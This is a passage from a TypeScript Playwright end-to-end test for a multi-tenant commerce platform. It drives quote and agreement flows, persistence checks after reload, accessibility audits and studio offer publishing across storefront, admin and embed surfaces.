            .locator('[data-testid="glass-receipt"]')
            .waitFor({ state: "visible" });
          // Wait via frame evaluation for quote result in #receipt-out
          await frame.waitForFunction(() => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes("kernel.quote.created")
            );
          });
          const commitBtn = frame
            .locator('[data-action-id="commit_agreement"]')
            .first();
          await commitBtn.click();
          await frame.waitForFunction(() => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes("kernel.agreement.committed")
            );
          });
          const preCommitText = await frame
            .locator('[data-testid="glass-receipt"]')
            .textContent();
          const preCommitJson = JSON.parse(preCommitText || "{}");
          agreementIdAfterReload = preCommitJson.result?.agreement?.id ?? null;
          assert.ok(
            agreementIdAfterReload,
            "agreement ID missing in pre-reload receipt",
          );

          // Full page reload in Chromium and verify server-reloaded receipt from PostgreSQL!
          await page.reload({ waitUntil: "networkidle" });
          await dismissPrivacyIfPresent(page);
          const reloadedBox = page.locator(
            '[data-testid="trusted-reloaded-receipt"]',
          );
          await reloadedBox.waitFor({ state: "visible" });
          const reloadedText = await reloadedBox.textContent();
          const reloadedJson = JSON.parse(reloadedText || "{}");
          assert.equal(reloadedJson.reloadedFromServer, true);
          assert.equal(
            reloadedJson.persistedAgreementId,
            agreementIdAfterReload,
          );
          assert.ok(
            reloadedJson.persistedLedger?.conservedNetByUnit,
            "persisted ledger missing after browser reload",
          );
          const reloadedFrame = await getIsolatedFrame(page);
          await reloadedFrame.waitForFunction((aid: string) => {
            const el = document.querySelector('[data-testid="glass-receipt"]');
            return (
              el &&
              el.textContent &&
              el.textContent.includes(aid) &&
              el.textContent.includes("reloadedFromServer")
            );
          }, agreementIdAfterReload);
        }

        await ctx.close();
        viewportResults.push({ ...vp, ...metrics, agreementIdAfterReload });
      }
      evidence.twoWorlds.dtcDirections.push({
        direction: dir,
        digest: dirDigest,
        viewports: viewportResults,
      });
    }
    assert.equal(
      dtcBgColors.size,
      3,
      `expected 3 distinct DTC visual palettes, got ${Array.from(dtcBgColors).join(", ")}`,
    );

    // A shop's own frontend passes the same measured build and browser check, and each fault stops it.
    evidence.customFrontends = await customFrontends(
      fixture,
      fixture.fleetTenant,
    );

    // Non-shop worlds driven by exact same unchanged Glass generator!
    for (const nonShop of [
      {
        key: "fleet",
        tenant: fixture.fleetTenant,
        brand: "Alpine Heavy Fleet",
        direction: "utilitarian",
        evaluator: "eval.linear",
      },
      {
        key: "holdoutWasm",
        tenant: fixture.holdoutTenant,
        brand: "Holdout Telemetry",
        direction: "editorial",
        evaluator: "val.holdout_glass_wasm",
      },
    ]) {
      const artDigest = await release(fixture, nonShop.tenant, {
        brandName: nonShop.brand,
        directionId: nonShop.direction,
        surface: "storefront",
      });

      // Desktop interactive + reload + Mobile responsiveness + axe-core
      const mCtx = await browser.newContext({
        viewport: { width: 375, height: 812 },
      });
      const mPage = await mCtx.newPage();
      await mPage.goto(
        `${fixture.base}/?shop=${nonShop.tenant.id}#commerce-flow`,
        { waitUntil: "networkidle" },
      );
      await dismissPrivacyIfPresent(mPage);
      const mFrame = await getIsolatedFrame(mPage);
      await mFrame.locator("#actions-root").waitFor({ state: "visible" });
      let axeViolations = await runAxeAudit(
        mFrame,
        fixture.axePath,
        `${nonShop.key}-mobile`,
      );
      const mOverflow = await mFrame.evaluate(
        () => document.documentElement.scrollWidth <= window.innerWidth,
      );
      assert.equal(mOverflow, true, `${nonShop.key} mobile overflow detected`);
      await mCtx.close();

      const dCtx = await browser.newContext({
        viewport: { width: 1280, height: 800 },
      });
      const dPage = await dCtx.newPage();
      await dPage.goto(
        `${fixture.base}/?shop=${nonShop.tenant.id}#commerce-flow`,
        { waitUntil: "networkidle" },
      );
      await dismissPrivacyIfPresent(dPage);
      await signInShopper(dPage, nonShop.tenant);
      const dFrame = await getIsolatedFrame(dPage);
      await dFrame.locator("#actions-root").waitFor({ state: "visible" });
      axeViolations += await runAxeAudit(
        dFrame,
        fixture.axePath,
        `${nonShop.key}-desktop`,
      );

      await dFrame
        .locator('[data-action-id^="request_quote:"]')
        .first()
        .click();
      await dFrame.waitForFunction(() => {
        const el = document.querySelector('[data-testid="glass-receipt"]');
        return (
          el &&
          el.textContent &&
          el.textContent.includes("kernel.quote.created")
        );
      });
      const quoted = JSON.parse(
        (await dFrame.locator('[data-testid="glass-receipt"]').textContent()) ||
          "{}",
      );
      assert.equal(quoted.result.valuationPort.portId, nonShop.evaluator);
      await dFrame
        .locator('[data-action-id="commit_agreement"]')
        .first()
        .click();
      await dFrame.waitForFunction(() => {
        const el = document.querySelector('[data-testid="glass-receipt"]');
        return (
          el &&
          el.textContent &&
          el.textContent.includes("kernel.agreement.committed")
        );
      });
      const recJson = JSON.parse(
        (await dFrame.locator('[data-testid="glass-receipt"]').textContent()) ||
          "{}",
      );
      const agrId = recJson.result?.agreement?.id as string;
      assert.ok(agrId, `${nonShop.key} missing agreementId`);

      // Full page reload -> server-verified persisted receipt & ledger!
      await dPage.reload({ waitUntil: "networkidle" });
      await dismissPrivacyIfPresent(dPage);
      const relBox = dPage.locator('[data-testid="trusted-reloaded-receipt"]');
      await relBox.waitFor({ state: "visible" });
      const relJson = JSON.parse((await relBox.textContent()) || "{}");
      assert.equal(relJson.reloadedFromServer, true);
      assert.equal(relJson.persistedAgreementId, agrId);
      assert.ok(relJson.persistedLedger?.conservedNetByUnit);
      await dCtx.close();

      evidence.twoWorlds[nonShop.key] = {
        digest: artDigest,
        agreementId: agrId,
        reloadedFromServer: true,
        axeViolations,
      };
    }

    // -------------------------------------------------------------------------
    // 3. Controlled Workspace Renderer in Admin Studio + Embed surface
    // -------------------------------------------------------------------------
    await release(fixture, fixture.dtcTenant, {
      brandName: "NordAtelier Studio",
      directionId: "editorial",
      surface: "admin",
      locale: "en",
    });
    // The admin surface carries the merchant's own actions, so no shop address hands it out.
    const publicAdmin = await fetch(
      `${fixture.base}/store-api/commerce/glass/active?surface=admin`,
      { headers: { "x-tenant": fixture.dtcTenant.id } },
    );
    assert.equal(publicAdmin.status, 403);
    const adminCtx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const adminPage = await adminCtx.newPage();
    adminPage.setDefaultTimeout(20000);
    await adminPage.route("**/assets/__axe.min.js", async (route: any) => {
      await route.fulfill({
        status: 200,
        contentType: "application/javascript",
        body: fs.readFileSync(fixture.axePath, "utf8"),
      });
    });
    await openStudioWorkspace(adminPage, fixture, fixture.dtcTenant);
    const controlledCard = adminPage.locator(
      '[data-testid="controlled-workspace-renderer"]',
    );
    await controlledCard.waitFor({ state: "visible" });
    let adminViolations = await runAxeAudit(
      adminPage,
      fixture.axePath,
      "admin-controlled-renderer",
      '[data-testid="controlled-workspace-renderer"]',
      "/assets/__axe.min.js",
    );
    adminViolations += await runAxeAudit(
      adminPage,
      fixture.axePath,
      "admin-trusted-shell",
      '[data-testid="trusted-host-shell"]',
      "/assets/__axe.min.js",
    );

    evidence.studioDock = await proposeInStudio(adminPage);

    const adminEisLogs: Array<{ url: string; status: number; body: string }> =
      [];
    adminPage.on("response", async (resp: any) => {
      const u = resp.url();
      if (u.includes("/commerce/eis/")) {
        adminEisLogs.push({
          url: u,
          status: resp.status(),
          body: (await resp.text().catch(() => "")).slice(0, 400),
        });
      }
    });
    await adminPage
      .locator('[data-testid="controlled-refresh-btn"]')
      .click()
      .catch(() => {});
    const execInspectBtn = controlledCard
      .locator('[data-action-id="inspect_project_lock"] button')
      .first();
    try {
      await execInspectBtn.waitFor({ state: "visible", timeout: 10000 });
    } catch (e) {
      const cardText = await controlledCard.innerText().catch(() => "");
      throw new Error(
        `Missing inspect_project_lock btn: ${String(e)}\nCARD: ${cardText.slice(0, 600)}\nLOGS: ${JSON.stringify(adminEisLogs)}`,
      );
    }
    await execInspectBtn.click();
    const controlledReceipt = adminPage.locator(
      '[data-testid="controlled-receipt"]',
    );
    await controlledReceipt.waitFor({ state: "visible" });
    const cReceiptTxt = await controlledReceipt.textContent();
    assert.ok(cReceiptTxt && cReceiptTxt.includes("inspect_project_lock"));
    // Publish through Studio and independently read back the same revision from the buyer API.
    {
      const composer = adminPage.locator(
        'section[aria-label="Combine business models"],section[aria-label="Geschäftsmodelle kombinieren"]',
      );
      const checks = composer.getByRole("checkbox");
      await checks.nth(1).waitFor();
      await checks.nth(0).check();
      await checks.nth(1).check();
      await composer
        .getByLabel(/Model ID|Modell-ID/i)
        .fill("browser-composition");
      const req = () =>
        adminPage.waitForResponse((response: any) =>
          response.url().endsWith("/models/compile"),
        );
      const preview = req();
      await composer
        .getByRole("button", {
          name: /Generate and review|Erstellen und prüfen/,
        })
        .click();
      assert.equal((await preview).status(), 200);
      const publish = composer.getByRole("button", {
        name: /Publish combined offer|Gemeinsames Angebot veröffentlichen/,
      });
      await publish.waitFor();
      // The review lists the tasks of each of the four channels.
      const channels = composer.locator("summary", { hasText: /· \d+\s*$/ });
      assert.equal(await channels.count(), 4);
      const saved = req();
      await publish.click();
      const res = await saved;
      assert.equal(res.status(), 200);
      const publishedOffer = await res.json();
      assert.equal(publishedOffer.rootId, "browser-composition");
      await adminPage.reload();
      await composer
        .getByText(/browser-composition/)
        .first()
        .waitFor();
      const models = await adminPage.request.get(
        fixture.base + "/store-api/commerce/models",
        { headers: { "x-tenant": fixture.dtcTenant.id } },
      );
      const model = (await models.json()).models.find(
        (m: any) => m.id === "browser-composition",
      );
      assert.equal(model.digest, publishedOffer.digest);

      assert.ok(model.offerPlan.lines.length >= 2);
      evidence.studioComposition = {
        version: model.version,
        lines: model.offerPlan.lines.length,
        surfaces: 4,
      };
    }
    evidence.approvalInStudio = await approveInStudio(
      browser,
      fixture,
      adminPage,
    );
    await adminCtx.close();
    evidence.adminControlledRenderer = {
      rendered: true,
      executedVerb: "inspect_project_lock",
      axeViolations: adminViolations,
    };

    // Embed surface flow
    const embedDigest = await release(fixture, fixture.fleetTenant, {
      brandName: "Alpine Fleet Embed",
      directionId: "editorial",
      surface: "embed",
    });

    const embedCtx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const embedPage = await embedCtx.newPage();
    await embedPage.goto(
      `${fixture.base}/?shop=${fixture.fleetTenant.id}&glassSurface=embed#commerce-flow`,
      {
        waitUntil: "networkidle",
      },
    );
    await dismissPrivacyIfPresent(embedPage);
    await signInShopper(embedPage, fixture.fleetTenant);
    const embedFrame = await getIsolatedFrame(embedPage);
    await embedFrame.locator("#actions-root").waitFor({ state: "visible" });
    const embedViolations = await runAxeAudit(
      embedFrame,
      fixture.axePath,
      "embed-surface",
    );
    await embedFrame
      .locator('[data-action-id^="request_quote:"]')
      .first()
      .click();
    await embedFrame.waitForFunction(() => {
      const el = document.querySelector('[data-testid="glass-receipt"]');
      return (
        el && el.textContent && el.textContent.includes("kernel.quote.created")
      );
    });
    await embedFrame
      .locator('[data-action-id="commit_agreement"]')
      .first()
      .click();
    await embedFrame.waitForFunction(() => {
      const el = document.querySelector('[data-testid="glass-receipt"]');
      return (
        el &&
        el.textContent &&
        el.textContent.includes("kernel.agreement.committed")
      );
    });
    const embedAgrId = JSON.parse(
      (await embedFrame
        .locator('[data-testid="glass-receipt"]')
        .textContent()) || "{}",
    ).result?.agreement?.id;
    await embedPage.reload({ waitUntil: "domcontentloaded" });
    await dismissPrivacyIfPresent(embedPage);
    const embedRelBox = embedPage.locator(
      '[data-testid="trusted-reloaded-receipt"]',
    );
    await embedRelBox.waitFor({ state: "visible" });
    const embedReloaded = JSON.parse((await embedRelBox.textContent()) || "{}");
    assert.equal(embedReloaded.reloadedFromServer, true);
    assert.equal(embedReloaded.persistedAgreementId, embedAgrId);
    await embedCtx.close();

    evidence.embedSurface = {
      digest: embedDigest,
      agreementId: embedAgrId,
      reloadedFromServer: true,
      axeViolations: embedViolations,
    };

    if (fixture.summaryOut) {
      fs.writeFileSync(fixture.summaryOut, JSON.stringify(evidence, null, 2));
    }
    console.log("PASS glass.spec.ts:", JSON.stringify(evidence));
  } finally {
    await browser.close();
  }
}

await main();
